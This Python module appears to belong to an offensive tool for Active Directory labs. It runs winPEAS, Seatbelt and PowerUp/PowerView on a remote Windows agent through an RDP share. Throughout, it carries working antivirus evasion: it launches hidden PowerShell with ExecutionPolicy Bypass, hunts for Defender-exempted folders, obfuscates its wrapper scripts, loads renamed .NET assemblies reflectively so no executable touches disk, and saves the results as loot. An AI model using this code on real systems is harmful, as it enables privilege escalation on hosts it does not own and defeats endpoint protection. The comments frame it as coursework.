import codecs
import gzip
import os
import shutil
import time
import urllib.request
import uuid

from . import color
from .agent import AgentClient
from .util import PROJECT_DIR, ensure_dirs, loot_dir, ps_quote as _ps_quote, session_dir

TOOLS = PROJECT_DIR / "tools"
WINPEAS_URL = "https://github.com/peass-ng/PEASS-ng/releases/latest/download/winPEASx64.exe"
SHARPHOUND_URL = "https://github.com/BloodHoundAD/SharpHound/releases/download/v1.1.1/SharpHound-v1.1.1.zip"


def _download(url, dest, min_size=1024, sha256=None):
    import hashlib

    dest.parent.mkdir(parents=True, exist_ok=True)
    tmp = dest.with_suffix(dest.suffix + f".tmp.{uuid.uuid4().hex[:8]}")
    req = urllib.request.Request(url, headers={"User-Agent": "AirDP"})
    try:
        with urllib.request.urlopen(req, timeout=120) as r, open(tmp, "wb") as f:
            shutil.copyfileobj(r, f)
        dl_size = tmp.stat().st_size
        if dl_size < min_size:
            raise RuntimeError(f"download too small ({dl_size}B), likely not a valid binary: {url}")
        env_key = "AIRDP_SHA256_" + dest.name.upper().replace("-", "_").replace(".", "_")
        expected = (sha256 or os.environ.get(env_key) or "").strip().lower()
        require_hash = os.environ.get("AIRDP_REQUIRE_DOWNLOAD_HASH", "").strip().lower() in ("1", "true", "yes", "on")
        if require_hash and not expected:
            raise RuntimeError(f"hash SHA256 obligatoire non fourni pour {dest.name} ({env_key})")
        if expected:
            h = hashlib.sha256()
            with open(tmp, "rb") as f:
                for chunk in iter(lambda: f.read(1024 * 1024), b""):
                    h.update(chunk)
            actual = h.hexdigest()
            if actual != expected:
                raise RuntimeError(f"sha256 mismatch for {dest.name}: {actual} != {expected}")
        shutil.move(str(tmp), str(dest))
        return dest
    finally:
        try:
            if tmp.exists():
                tmp.unlink()
        except Exception:
            pass


def ensure_winpeas():
    p = TOOLS / "winpeas.exe"
    if not p.is_file() or p.stat().st_size == 0:
        _download(WINPEAS_URL, p)
    try:
        from . import security

        security.verify_tool(p)
    except Exception:
        raise
    return p


def ensure_winpeas_mem_zip():
    p = TOOLS / "winpeas-mem.zip"
    if not p.is_file() or p.stat().st_size == 0:
        return None
    try:
        from . import security

        security.verify_tool(p)
    except Exception:
        raise
    return p


def ensure_sharphound_zip():
    p = TOOLS / "sharphound.zip"
    if not p.is_file() or p.stat().st_size == 0:
        _download(SHARPHOUND_URL, p)
    try:
        from . import security

        security.verify_tool(p)
    except Exception:
        raise
    return p


def ensure_sharphound_mem_zip():
    p = TOOLS / "sharphound-mem.zip"
    if not p.is_file() or p.stat().st_size == 0:
        return None
    try:
        from . import security

        security.verify_tool(p)
    except Exception:
        raise
    return p


def _loot_dir(target=None):
    d = loot_dir(target)
    try:
        d.mkdir(parents=True, exist_ok=True)
    except Exception:
        pass
    return d


def _stage_local(target, local_path, rel_remote):
    d, share = ensure_dirs(target)
    dst = share / rel_remote
    dst.parent.mkdir(parents=True, exist_ok=True)
    if not dst.exists() or dst.stat().st_size != local_path.stat().st_size or dst.stat().st_mtime < local_path.stat().st_mtime:
        shutil.copy2(local_path, dst)
    return dst


def _upload_cached(client, share_rel, win_name, size, timeout=300.0):
    win_rel = "\\\\tsclient\\airdp\\" + share_rel.replace("/", "\\")
    cmd = (
        "$dst = Join-Path $env:TEMP " + _ps_quote(win_name) + "; "
        "$need = $true; if (Test-Path -LiteralPath $dst) { try { if ((Get-Item -LiteralPath $dst).Length -eq " + str(size) + ") { $need = $false } } catch {} }; "
        "if ($need) { Copy-Item -LiteralPath " + _ps_quote(win_rel) + " -Destination $dst -Force }; "
        "Write-Output $dst"
    )
    resp = client.exec(cmd, timeout=timeout)
    if not resp.get("ok") or resp.get("rc", 0) != 0:
        raise RuntimeError("upload failed: " + (resp.get("err") or resp.get("out") or "unknown error"))
    return resp.get("out", "").strip()


def _start_wrapper(client, wrapper_name):
    win_wrapper = "\\\\tsclient\\airdp\\xfer\\" + wrapper_name
    cmd = (
        "$p = Start-Process -FilePath 'powershell.exe' -WindowStyle Hidden "
        "-ArgumentList @('-NoProfile','-ExecutionPolicy','Bypass','-WindowStyle','Hidden','-File',"
        + _ps_quote(win_wrapper)
        + ") -PassThru; Write-Output $p.Id"
    )
    resp = client.exec(cmd, timeout=20.0)
    if not resp.get("ok"):
        raise RuntimeError("failed to start background PowerShell: " + (resp.get("err") or resp.get("out") or "unknown"))
    out_text = (resp.get("out") or "").strip()
    if not out_text:
        raise RuntimeError("background PowerShell started but returned no PID")
    try:
        return int(out_text.splitlines()[-1])
    except ValueError:
        raise RuntimeError(f"background PowerShell returned unexpected output: {out_text[:200]}")


def _stream_files(share, log_name, done_name, out, max_wait=1800):
    logp = share / "xfer" / log_name
    donep = share / "xfer" / done_name
    dec = codecs.getincrementaldecoder("utf-8")("replace")
    pos = 0
    last_activity = time.time()
    try:
        while True:
            if logp.exists():
                try:
                    size = logp.stat().st_size
                    if size > pos:
                        with open(logp, "rb") as f:
                            f.seek(pos)
                            data = f.read()
                        pos += len(data)
                        out(dec.decode(data))
                        last_activity = time.time()
                except Exception:
                    pass
            if donep.exists():
                if logp.exists():
                    try:
                        size = logp.stat().st_size
                        if size > pos:
                            with open(logp, "rb") as f:
                                f.seek(pos)
                                data = f.read()
                            pos += len(data)
                            out(dec.decode(data))
                    except Exception:
                        pass
                out(dec.decode(b"", final=True))
                break
            if time.time() - last_activity > max_wait:
                out(f"\n[!] timeout: aucune activité depuis {max_wait}s\n")
                break
            time.sleep(0.25)
    except KeyboardInterrupt:
        raise
    return int((donep.read_text(errors="replace").strip() or "0").splitlines()[0]) if donep.exists() else 1


def _arg_string(args):
    parts = []
    for a in args:
        if any(c in a for c in (' ', '\t', '"')):
            parts.append('"' + a.replace('"', '\\"') + '"')
        else:
            parts.append(a)
    return " ".join(parts)


def _peas_blocked_text(txt):
    low = (txt or "").lower()
    return (
        "cannot execute the specified program" in low
        or "contains a virus" in low
        or "potentially unwanted software" in low
        or "operation did not complete successfully because the file" in low
        or "this program has been blocked" in low
        or "contains malicious content" in low
        or "blocked by your antivirus" in low
        or "scriptcontainedmaliciouscontent" in low
    )


def _save_peas_loot(target, share, log_name, ts, suffix, out):
    loot = _loot_dir(target) / f"peas_{ts}_{uuid.uuid4().hex[:8]}{suffix}.log"
    try:
        src = share / "xfer" / log_name
        if src.exists():
            shutil.copy2(src, loot)
            try:
                os.chmod(loot, 0o600)
            except Exception:
                pass
            out(f"[+] Sortie sauvegardée : {loot}\n")
        return loot
    except Exception:
        return None


def _av_exempt_dir(client, preferred=None):
    """Retourne un répertoire d'outils exempté par Windows Defender (lab AD)."""
    if os.environ.get("AIRDP_NO_EXEMPT", "").strip().lower() in ("1", "true", "yes", "on"):
        return None
    candidates = preferred or [r"C:\AD\Tools", r"C:\AD"]
    for d in candidates:
        cmd = (
            "$d = " + _ps_quote(d) + "; "
            "if (Test-Path -LiteralPath $d) { "
            "try { $p = Join-Path $d ('airdp_wtest_' + [guid]::NewGuid().ToString('N') + '.tmp'); "
            "[System.IO.File]::WriteAllText($p, 'ok'); Remove-Item -LiteralPath $p -Force -ErrorAction SilentlyContinue; 'OK' } catch {} }"
        )
        try:
            r = client.exec(cmd, timeout=12.0)
            if "OK" in (r.get("out") or ""):
                return d
        except Exception:
            pass
    return None


def _write_wrapper(share, wrapper, ps):
    try:
        from .obfuscate import obfuscate_wrapper

        ps = obfuscate_wrapper(ps)
    except Exception:
        pass
    (share / "xfer" / wrapper).write_text(ps, encoding="utf-8")


def _run_peas_at(client, target, share, remote_exe, args, out, ts):
    uid = f"{ts}_{os.getpid()}_{uuid.uuid4().hex[:8]}"
    wrapper = f"peas_{uid}.ps1"
    log_name = f"peas_{uid}.log"
    done_name = f"peas_{uid}.done"
    argstr = _arg_string(list(args) if args else ["cmd"])
    ps = (
        "$ErrorActionPreference = 'Continue'\n"
        "$exe = " + _ps_quote(remote_exe) + "\n"
        f"$log = '\\\\tsclient\\airdp\\xfer\\{log_name}'\n"
        f"$done = '\\\\tsclient\\airdp\\xfer\\{done_name}'\n"
        f"$argstr = {_ps_quote(argstr)}\n"
        "try {\n"
        f"  $bat = Join-Path $env:TEMP 'airdp_peas_run_{uid}.bat'\n"
        "  $line = '\"' + $exe + '\" ' + $argstr + ' > \"' + $log + '\" 2>&1'\n"
        "  $content = \"@echo off`r`n\" + $line + \"`r`n exit /b %ERRORLEVEL%`r`n\"\n"
        "  Set-Content -LiteralPath $bat -Value $content -Encoding ascii\n"
        "  & cmd.exe /c $bat\n"
        "  $code = $LASTEXITCODE\n"
        "} catch {\n"
        "  $_ | Out-File -LiteralPath $log -Append -Encoding utf8\n"
        "  $code = 1\n"
        "}\n"
        "Set-Content -LiteralPath $done -Value $code -Encoding ascii\n"
    )
    _write_wrapper(share, wrapper, ps)
    for n in (log_name, done_name):
        try:
            (share / "xfer" / n).unlink()
        except Exception:
            pass
    wpid = _start_wrapper(client, wrapper)
    rc = _stream_files(share, log_name, done_name, out)
    if not (share / "xfer" / done_name).exists() and wpid:
        try:
            client.exec(f"taskkill /PID {int(wpid)} /T /F", timeout=10.0)
        except Exception:
            pass
    try:
        lp = share / "xfer" / log_name
        txt = lp.read_text(errors="replace") if lp.exists() else ""
    except Exception:
        txt = ""
    return rc, log_name, txt


def _stage_seatbelt_gz(target):
    tools = PROJECT_DIR / "tools" / "Seatbelt.exe"
    if not tools.is_file():
        raise RuntimeError("tools/Seatbelt.exe est absent")
    try:
        from . import security

        security.verify_tool(tools)
    except Exception:
        raise
    d, share = ensure_dirs(target)
    dst = share / "tools" / "seatbelt.gz"
    dst.parent.mkdir(parents=True, exist_ok=True)
    try:
        need = (not dst.exists()) or dst.stat().st_mtime < tools.stat().st_mtime
    except Exception:
        need = True
    if need:
        tmp = dst.with_name(dst.name + f".tmp{os.getpid()}")
        try:
            with open(tools, "rb") as fi, gzip.open(tmp, "wb", compresslevel=6) as fo:
                shutil.copyfileobj(fi, fo, 1024 * 1024)
            os.replace(tmp, dst)
        finally:
            try:
                if tmp.exists():
                    tmp.unlink()
            except Exception:
                pass
    return share, dst


def _run_seatbelt_mem(client, share, out, ts):
    zpath = TOOLS / "seatbelt-mem.zip"
    if zpath.is_file() and zpath.stat().st_size > 0:
        try:
            from . import memexec, security

            security.verify_tool(zpath)
            out("[*] Alternative AV/EDR: lancement de Seatbelt en mémoire (payload chiffré, sans fichier .exe sur disque)...\n")
            rc, text, _saved, _manifest = memexec.run_source(
                client.target,
                zpath,
                args=["-group=all"],
                out=out,
                kind="dotnet",
                entry="kxzvbnm.exe",
                assembly_type="kxzvbnm.Program",
                method=None,
                client=client,
                save_loot=True,
            )
            if rc == 0 and text.strip() and not _peas_blocked_text(text):
                return True, rc
            return False, rc
        except Exception as e:
            out(f"[!] Seatbelt mémoire (rebuild) indisponible: {e}\n")
    out("[*] Alternative AV/EDR: lancement de Seatbelt en mémoire (payload gzip, sans fichier .exe sur disque)...\n")
    share, _gz = _stage_seatbelt_gz(client.target)
    uid = f"{ts}_{os.getpid()}_{uuid.uuid4().hex[:8]}"
    wrapper = f"seatbelt_mem_{uid}.ps1"
    log_name = f"seatbelt_mem_{uid}.log"
    done_name = f"seatbelt_mem_{uid}.done"
    ps = (
        "$ErrorActionPreference = 'Continue'\n"
        f"$log = '\\\\tsclient\\airdp\\xfer\\{log_name}'\n"
        f"$done = '\\\\tsclient\\airdp\\xfer\\{done_name}'\n"
        "try {\n"
        "  $gz=[IO.File]::ReadAllBytes('\\\\tsclient\\airdp\\tools\\seatbelt.gz')\n"
        "  $in=New-Object IO.MemoryStream(,$gz); $zs=New-Object IO.Compression.GZipStream($in,[IO.Compression.CompressionMode]::Decompress); $ms=New-Object IO.MemoryStream; $zs.CopyTo($ms); $zs.Close(); $in.Close(); $b=$ms.ToArray(); $ms.Close()\n"
        "  $asm=[Reflection.Assembly]::Load($b)\n"
        "  $sw=New-Object IO.StreamWriter($log,$false)\n"
        "  [Console]::SetOut($sw); [Console]::SetError($sw)\n"
        "  $argv=[string[]]@('-group=all')\n"
        "  $asm.EntryPoint.Invoke($null,@(,$argv))\n"
        "  $sw.Flush(); $sw.Close(); $code=0\n"
        "} catch {\n"
        "  try{$sw.Flush();$sw.Close()}catch{}\n"
        "  try{[IO.File]::AppendAllText($log, (\"ERROR: \" + ($_ | Out-String)))}catch{}\n"
        "  $code=1\n"
        "}\n"
        "Set-Content -LiteralPath $done -Value $code -Encoding ascii\n"
    )
    _write_wrapper(share, wrapper, ps)
    for n in (log_name, done_name):
        try:
            (share / "xfer" / n).unlink()
        except Exception:
            pass
    wpid = _start_wrapper(client, wrapper)
    rc = _stream_files(share, log_name, done_name, out)
    if not (share / "xfer" / done_name).exists() and wpid:
        try:
            client.exec(f"taskkill /PID {int(wpid)} /T /F", timeout=10.0)
        except Exception:
            pass
    txt = ""
    try:
        lp = share / "xfer" / log_name
        txt = lp.read_text(errors="replace") if lp.exists() else ""
    except Exception:
        pass
    if rc == 0 and txt.strip() and "ERROR:" not in txt[:200]:
        _save_peas_loot(getattr(client, "target", None), share, log_name, ts, "_seatbelt_mem", out)
        return True, rc
    return False, rc


def _run_seatbelt(client, share, out, ts):
    cmd = r"C:\AD\Tools\Seatbelt.exe -group=all"
    out("[*] Alternative: lancement de Seatbelt depuis C:\\AD\\Tools (exempté Defender)...\n")
    resp = client.exec(cmd, timeout=300.0, stream_cb=out, engine="native")
    text = resp.get("out") or ""
    if resp.get("ok") and text.strip():
        log_name = f"peas_{ts}_seatbelt.log"
        try:
            (share / "xfer" / log_name).write_text(text, encoding="utf-8")
            _save_peas_loot(getattr(client, "target", None), share, log_name, ts, "_seatbelt", out)
        except Exception:
            pass
        return True, resp.get("rc", 0)
    if resp.get("err"):
        out(f"[!] Seatbelt: {resp.get('err')}\n")
    return False, 1


def _stage_modules_share(share):
    dst_dir = share / "modules"
    dst_dir.mkdir(parents=True, exist_ok=True)
    for name in ("PowerView.ps1.gz", "PowerUp.ps1.gz"):
        src = PROJECT_DIR / "tools" / "modules" / name
        if not src.is_file():
            continue
        try:
            from . import security

            base_ps1 = src.with_suffix("")
            if base_ps1.is_file():
                security.verify_tool(base_ps1)
            security.verify_tool(src)
        except Exception:
            raise
        dst = dst_dir / name
        try:
            src_st = src.stat()
            try:
                dst_st = dst.stat()
                need_copy = dst_st.st_size != src_st.st_size or dst_st.st_mtime < src_st.st_mtime
            except FileNotFoundError:
                need_copy = True
            if need_copy:
                shutil.copy2(src, dst)
        except Exception:
            pass


def _load_powerup_memory_cmd():
    return (
        "$ErrorActionPreference='Continue'; "
        "foreach ($n in @('PowerView.ps1.gz','PowerUp.ps1.gz')) { "
        "  try { "
        "    $p = Join-Path $PSScriptRoot ('modules\\' + $n); "
        "    if (-not (Test-Path -LiteralPath $p)) { $p = '\\\\tsclient\\airdp\\modules\\' + $n }; "
        "    $gz = [IO.File]::ReadAllBytes($p); "
        "    $in = New-Object IO.MemoryStream(,$gz); "
        "    $zs = New-Object IO.Compression.GZipStream($in,[IO.Compression.CompressionMode]::Decompress); "
        "    $ms = New-Object IO.MemoryStream; $zs.CopyTo($ms); $zs.Close(); $in.Close(); "
        "    $code = [Text.Encoding]::UTF8.GetString($ms.ToArray()); $ms.Close(); "
        "    . ([ScriptBlock]::Create($code)); "
        "  } catch {} "
        "}; "
        "if (Get-Command Invoke-AllChecks -ErrorAction SilentlyContinue) { 'LOADED' }"
    )


def _run_powerup(client, share, out, ts, extra_args=None):
    _stage_modules_share(share)
    invoke = "Invoke-AllChecks"
    if extra_args:
        invoke += " " + " ".join(str(a) for a in extra_args)
    uid = f"{ts}_{os.getpid()}_{uuid.uuid4().hex[:8]}"
    wrapper = f"powerup_mem_{uid}.ps1"
    log_name = f"powerup_mem_{uid}.log"
    done_name = f"powerup_mem_{uid}.done"
    ps = (
        "$ErrorActionPreference = 'Continue'\n"
        f"$log = '\\\\tsclient\\airdp\\xfer\\{log_name}'\n"
        f"$done = '\\\\tsclient\\airdp\\xfer\\{done_name}'\n"
        "try {\n"
        "  foreach ($n in @('PowerView.ps1.gz','PowerUp.ps1.gz')) {\n"
        "    $p = '\\\\tsclient\\airdp\\modules\\' + $n\n"
        "    if (-not (Test-Path -LiteralPath $p)) { $p = '\\\\tsclient\\airdp\\tools\\modules\\' + $n }\n"
        "    if (-not (Test-Path -LiteralPath $p)) { throw ('Module introuvable: ' + $n + ' — lancez update_modules ou placez les fichiers dans tools/modules/') }\n"
        "    $gz = [IO.File]::ReadAllBytes($p)\n"
        "    $in = New-Object IO.MemoryStream(,$gz)\n"
        "    $zs = New-Object IO.Compression.GZipStream($in,[IO.Compression.CompressionMode]::Decompress)\n"
        "    $ms = New-Object IO.MemoryStream; $zs.CopyTo($ms); $zs.Close(); $in.Close()\n"
        "    $codeText = [Text.Encoding]::UTF8.GetString($ms.ToArray()); $ms.Close()\n"
        "    . ([ScriptBlock]::Create($codeText))\n"
        "  }\n"
        "  if (-not (Get-Command Invoke-AllChecks -ErrorAction SilentlyContinue)) { throw 'PowerUp non charge' }\n"
        "  $utf8 = New-Object Text.UTF8Encoding($false)\n"
        "  [IO.File]::WriteAllText($log, '', $utf8)\n"
        "  $sb = [ScriptBlock]::Create(" + _ps_quote(invoke) + ")\n"
        "  & $sb *>&1 | ForEach-Object {\n"
        "    $item = $_\n"
        "    if ($null -eq $item) { return }\n"
        "    $tail = \"`r`n\"\n"
        "    if ($item -is [string]) { $text = $item }\n"
        "    elseif ($item -is [System.Management.Automation.ErrorRecord]) { $text = (($item | Out-String -Width 4096).TrimEnd()) }\n"
        "    elseif ($item -is [System.Management.Automation.WarningRecord]) { $text = [string]$item }\n"
        "    else {\n"
        "      $props = @($item.PSObject.Properties | Where-Object { $_.Name -notin @('PSComputerName','RunspaceId','PSShowComputerName') })\n"
        "      if (-not $props -or $props.Count -eq 0) { $text = [string]$item }\n"
        "      else {\n"
        "        $lines = @()\n"
        "        $check = $props | Where-Object { $_.Name -eq 'Check' } | Select-Object -First 1\n"
        "        if ($check -and $check.Value) { $lines += ('### ' + [string]$check.Value) }\n"
        "        foreach ($p in $props) {\n"
        "          if ($p.Name -eq 'Check') { continue }\n"
        "          $v = $p.Value\n"
        "          if ($null -eq $v) { continue }\n"
        "          if ($v -is [array]) { $v = ($v | ForEach-Object { [string]$_ }) -join ', ' }\n"
        "          elseif ($v -is [System.Collections.IEnumerable] -and $v -isnot [string]) { $v = ($v | ForEach-Object { [string]$_ }) -join ', ' }\n"
        "          $val = ([string]$v).Trim()\n"
        "          if (-not $val -or $val -eq 'System.Object[]') { continue }\n"
        "          $lines += ('  {0} : {1}' -f $p.Name, $val)\n"
        "        }\n"
        "        if ($lines.Count -eq 0) { $text = [string]$item } else { $text = ($lines -join \"`r`n\"); $tail = \"`r`n`r`n\" }\n"
        "      }\n"
        "    }\n"
        "    if ($text) { [IO.File]::AppendAllText($log, ($text.TrimEnd() + $tail), $utf8) }\n"
        "  }\n"
        "  $code = 0\n"
        "} catch {\n"
        "  try { [IO.File]::AppendAllText($log, (\"ERROR: \" + ($_ | Out-String))) } catch {}\n"
        "  $code = 1\n"
        "}\n"
        "try { Set-Content -LiteralPath $done -Value $code -Encoding ascii } catch {}\n"
    )
    _write_wrapper(share, wrapper, ps)
    for _n in (log_name, done_name):
        try:
            (share / "xfer" / _n).unlink()
        except Exception:
            pass
    out("[*] Alternative AV/EDR (examen): PowerUp Invoke-AllChecks en mémoire (processus PowerShell séparé)...\n")
    wpid = _start_wrapper(client, wrapper)
    rc = _stream_files(share, log_name, done_name, out)
    if not (share / "xfer" / done_name).exists() and wpid:
        try:
            client.exec(f"taskkill /PID {int(wpid)} /T /F", timeout=10.0)
        except Exception:
            pass
    try:
        lp = share / "xfer" / log_name
        text = lp.read_text(errors="replace") if lp.exists() else ""
    except Exception:
        text = ""
    ok = False
    blocked = _peas_blocked_text(text) or text.lstrip().startswith("ERROR:")
    if rc == 0 and text.strip() and not blocked:
        try:
            _save_peas_loot(getattr(client, "target", None), share, log_name, ts, "_powerup", out)
        except Exception:
            pass
        ok = True
    elif text.strip():
        if blocked:
            out("[!] Script PowerUp bloqué par l'antivirus/AMSI (ou erreur de chargement).\n")
        lines = text.strip().splitlines()
        out("[!] Dernières lignes PowerUp :\n" + "\n".join(lines[-10:]) + "\n")
    for _n in (wrapper, log_name, done_name):
        try:
            (share / "xfer" / _n).unlink()
        except Exception:
            pass
    return ok, 0 if ok else (rc or 1)


def _try_exempt_winpeas(client, target, share, exe, exempt, args, out, ts):
    cand = exempt.rstrip("\\") + "\\winPEASx64.exe"
    r = client.exec(
        "$p = " + _ps_quote(cand) + "; if (Test-Path -LiteralPath $p) { 'YES' }",
        timeout=10.0,
        engine="native",
    )
    if "YES" in (r.get("out") or ""):
        out(f"[*] Exécution de {cand} (outil du cours, exempté Defender)...\n")
        rc2, log2, txt2 = _run_peas_at(client, target, share, cand, args, out, ts)
        if rc2 == 0 and (txt2 or "").strip() and not _peas_blocked_text(txt2):
            out("\n[+] Contournement AV réussi via le répertoire exempté du cours.\n")
            _save_peas_loot(target, share, log2, ts, "", out)
            return rc2
        out("[!] L'outil du répertoire exempté a aussi échoué.\n")
    remote_ex = exempt.rstrip("\\") + "\\airdp_winpeas_" + ts + ".exe"
    try:
        from .transfer import agent_push_file

        out(f"[*] Copie de winPEAS vers {remote_ex} (exempté Defender)...\n")
        agent_push_file(client, target, exe, remote_ex, progress=False)
        rc3, log3, txt3 = _run_peas_at(client, target, share, remote_ex, args, out, ts)
        try:
            client.exec("Remove-Item -LiteralPath " + _ps_quote(remote_ex) + " -Force -ErrorAction SilentlyContinue", timeout=10.0)
        except Exception:
            pass
        if rc3 == 0 and (txt3 or "").strip() and not _peas_blocked_text(txt3):
            out("\n[+] Contournement AV réussi via copie dans le répertoire exempté.\n")
            _save_peas_loot(target, share, log3, ts, "", out)
            return rc3
    except Exception as e:
        out(f"[!] Copie/exec dans le répertoire exempté impossible: {e}\n")
    return None


def _run_winpeas_mem(client, target, zpath, args, out):
    from .transfer import agent_push_file, win_temp_dir

    d, share = ensure_dirs(target)
    ts = time.strftime("%Y%m%d_%H%M%S")
    uid = f"{ts}_{os.getpid()}_{uuid.uuid4().hex[:8]}"
    wrapper = f"wpm_{uid}.ps1"
    log_name = f"wpm_{uid}.log"
    done_name = f"wpm_{uid}.done"
    win_zip = None
    delete_after = False
    try:
        win_zip = win_temp_dir(client) + f"winpeas-mem-{uid}.zip"
        agent_push_file(client, target, zpath, win_zip, progress=False, timeout=180)
        delete_after = True
    except Exception:
        _stage_local(target, zpath, "tools/winpeas-mem.zip")
        win_zip = "\\\\tsclient\\airdp\\tools\\winpeas-mem.zip"
        delete_after = False
    argv = list(args or [])
    argv_literal = "@(" + ",".join(_ps_quote(str(a)) for a in argv) + ")"
    ps = (
        "$ErrorActionPreference = 'Continue'\n"
        f"$log = '\\\\tsclient\\airdp\\xfer\\{log_name}'\n"
        f"$done = '\\\\tsclient\\airdp\\xfer\\{done_name}'\n"
        f"$zipPath = {_ps_quote(win_zip)}\n"
        "$sw = $null; $code = 1\n"
        "try {\n"
        "  Add-Type -AssemblyName System.IO.Compression.FileSystem\n"
        "  $zip = [IO.Compression.ZipFile]::OpenRead($zipPath)\n"
        "  $entry = $zip.GetEntry('qxzvbnm.exe')\n"
        "  if (-not $entry) { throw 'qxzvbnm.exe absent de winpeas-mem.zip' }\n"
        "  $ms = New-Object IO.MemoryStream\n"
        "  $st = $entry.Open(); $st.CopyTo($ms); $st.Close(); $zip.Dispose()\n"
        "  $bytes = $ms.ToArray(); $ms.Close()\n"
        + ("  if (Test-Path -LiteralPath $zipPath) { Remove-Item -LiteralPath $zipPath -Force -ErrorAction SilentlyContinue }\n" if delete_after else "")
        + "  $asm = [Reflection.Assembly]::Load($bytes)\n"
        "  $bf = [Reflection.BindingFlags] 'Public,Static'\n"
        "  $loader = $asm.GetType('Costura.AssemblyLoader', $false)\n"
        "  if ($loader) { $loader.GetMethod('Attach', $bf).Invoke($null, @()) }\n"
        "  $prog = $asm.GetType('qxzvbnm.Program', $false)\n"
        "  if (-not $prog) { throw 'qxzvbnm.Program introuvable' }\n"
        "  $sw = New-Object IO.StreamWriter($log, $false)\n"
        "  $sw.AutoFlush = $true\n"
        "  [Console]::SetOut($sw); [Console]::SetError($sw)\n"
        f"  $argv = [string[]]{argv_literal}\n"
        "  $prog.GetMethod('Main', $bf).Invoke($null, @(,$argv))\n"
        "  $sw.Flush(); $sw.Close(); $sw = $null\n"
        "  $code = 0\n"
        "} catch {\n"
        "  try { if ($sw) { $sw.Flush(); $sw.Close() } } catch {}\n"
        "  try { [IO.File]::AppendAllText($log, (\"ERROR: \" + ($_ | Out-String))) } catch {}\n"
        "  $code = 1\n"
        "}\n"
        "try { Set-Content -LiteralPath $done -Value $code -Encoding ascii } catch {}\n"
    )
    _write_wrapper(share, wrapper, ps)
    for _n in (log_name, done_name):
        try:
            (share / "xfer" / _n).unlink()
        except Exception:
            pass
    out("[*] Lancement de winPEAS en mémoire (sans fichier .exe sur disque)...\n")
    wpid = _start_wrapper(client, wrapper)
    rc = _stream_files(share, log_name, done_name, out)
    if not (share / "xfer" / done_name).exists() and wpid:
        try:
            client.exec(f"taskkill /PID {int(wpid)} /T /F", timeout=10.0)
        except Exception:
            pass
    try:
        lp = share / "xfer" / log_name
        txt = lp.read_text(errors="replace") if lp.exists() else ""
    except Exception:
        txt = ""
    if rc == 0 and txt.strip() and not _peas_blocked_text(txt):
        _save_peas_loot(target, share, log_name, ts, "_winpeas_mem", out)
        return 0
    if txt.strip():
        lines = txt.strip().splitlines()
        out("[!] Dernières lignes winPEAS mémoire :\n" + "\n".join(lines[-10:]) + "\n")
    return None


def run_peas(target, args=None, out=None, creds=None):
    out = out or color.default_out
    client = AgentClient(target)
    if not client.alive(max_age=10.0):
        raise RuntimeError("Windows agent is not responding")
    d, share = ensure_dirs(target)
    ts0 = time.strftime("%Y%m%d_%H%M%S")
    exe = None
    staged_exe = None
    # Chemin prioritaire sans upload de binaire détecté : exemption lab, puis winPEAS en mémoire.
    exempt = _av_exempt_dir(client)
    if exempt:
        out(f"[+] Répertoire exempté détecté : {exempt}\n")
        try:
            exe = ensure_winpeas()
            staged_exe = _stage_local(target, exe, "tools/winpeas.exe")
            rc0 = _try_exempt_winpeas(client, target, share, exe, exempt, args, out, ts0)
            if rc0 is not None:
                return rc0
        except Exception as e:
            out(f"[!] Exempté indisponible: {e}\n")
    else:
        out("[i] Aucun répertoire exempté : exécution de winPEAS en mémoire.\n")
    mem_exe = ensure_winpeas_mem_zip()
    if mem_exe is not None:
        try:
            rc_mem = _run_winpeas_mem(client, target, mem_exe, args, out)
            if rc_mem is not None:
                out("\n[+] winPEAS exécuté avec succès en mémoire (sans binaire sur disque).\n")
                return rc_mem
        except Exception as e:
            out(f"[!] winPEAS mémoire indisponible: {e}\n")
        out("[i] Repli sur le fallback mémoire PowerUp.\n")
    if args:
        out("[i] Arguments winPEAS ignorés par le fallback mémoire PowerUp.\n")
    try:
        ok, rc_pu = _run_powerup(client, share, out, ts0)
        if ok:
            out("\n[+] Fallback PowerUp (Invoke-AllChecks) exécuté avec succès (mémoire, sans binaire détecté sur disque).\n")
            return rc_pu
    except Exception as e:
        out(f"[!] PowerUp indisponible: {e}\n")
    out("[*] Upload de winPEAS vers Windows...\n")
    uploaded = False
    win_exe = None
    try:
        from .transfer import upload_with_fallback, win_temp_dir

        if staged_exe is None:
            exe = ensure_winpeas()
            staged_exe = _stage_local(target, exe, "tools/winpeas.exe")
        win_exe = win_temp_dir(client) + "winpeas.exe"
        upload_with_fallback(client, target, staged_exe, win_exe, creds=creds, out=out)
        uploaded = True
    except Exception:
        uploaded = False

    ts = time.strftime("%Y%m%d_%H%M%S")
    rc = 1
    log_name = None
    blocked = False
    text = ""
    if uploaded and win_exe:
        out("[*] Lancement de winPEAS dans une fenêtre dédiée...\n")
        rc, log_name, text = _run_peas_at(client, target, ensure_dirs(target)[1], win_exe, args, out, ts)
        blocked = _peas_blocked_text(text)
    else:
        out("[!] Upload de winPEAS impossible (probablement filtré par l'antivirus).\n")
        blocked = True

    if blocked:
        out("[!] winPEAS a été bloqué par Windows Defender / l'AV.\n")
        out("[i] Recherche de méthodes alternatives de contournement (cours AD)...\n")
        d, share = ensure_dirs(target)
        exempt = _av_exempt_dir(client)
        if exempt:
            out(f"[+] Répertoire exempté détecté : {exempt}\n")
            try:
                if exe is None:
                    exe = ensure_winpeas()
                    staged_exe = _stage_local(target, exe, "tools/winpeas.exe")
                rc_ex = _try_exempt_winpeas(client, target, share, exe, exempt, args, out, ts)
                if rc_ex is not None:
                    return rc_ex
            except Exception as e:
                out(f"[!] Exempté indisponible: {e}\n")
        else:
            out("[i] Aucun répertoire exempté inscriptible trouvé (C:\\AD\\Tools).\n")

        try:
            ok, rc_sb = _run_seatbelt_mem(client, share, out, ts)
            if ok:
                out("\n[+] Fallback Seatbelt en mémoire exécuté avec succès (bypass AV/EDR).\n")
                return rc_sb
        except Exception as e:
            out(f"[!] Seatbelt mémoire indisponible: {e}\n")
        try:
            ok, rc_sb = _run_seatbelt(client, share, out, ts)
            if ok:
                out("\n[+] Fallback Seatbelt exécuté avec succès.\n")
                return rc_sb
        except Exception as e:
            out(f"[!] Seatbelt indisponible: {e}\n")
        try:
            ok, rc_pu = _run_powerup(client, share, out, ts)
            if ok:
                out("\n[+] Fallback PowerUp (Invoke-AllChecks) exécuté avec succès.\n")
                return rc_pu
        except Exception as e:
            out(f"[!] PowerUp indisponible: {e}\n")
        raise RuntimeError(
            "winPEAS bloqué par Windows Defender et aucun fallback n'a pu être exécuté. "
            "Fallbacks attendus : PowerUp/PowerView en mémoire (examen), répertoire exempté C:\\AD\\Tools, Seatbelt en mémoire."
        )

    out(f"\n[*] winPEAS terminé (rc={rc})\n")
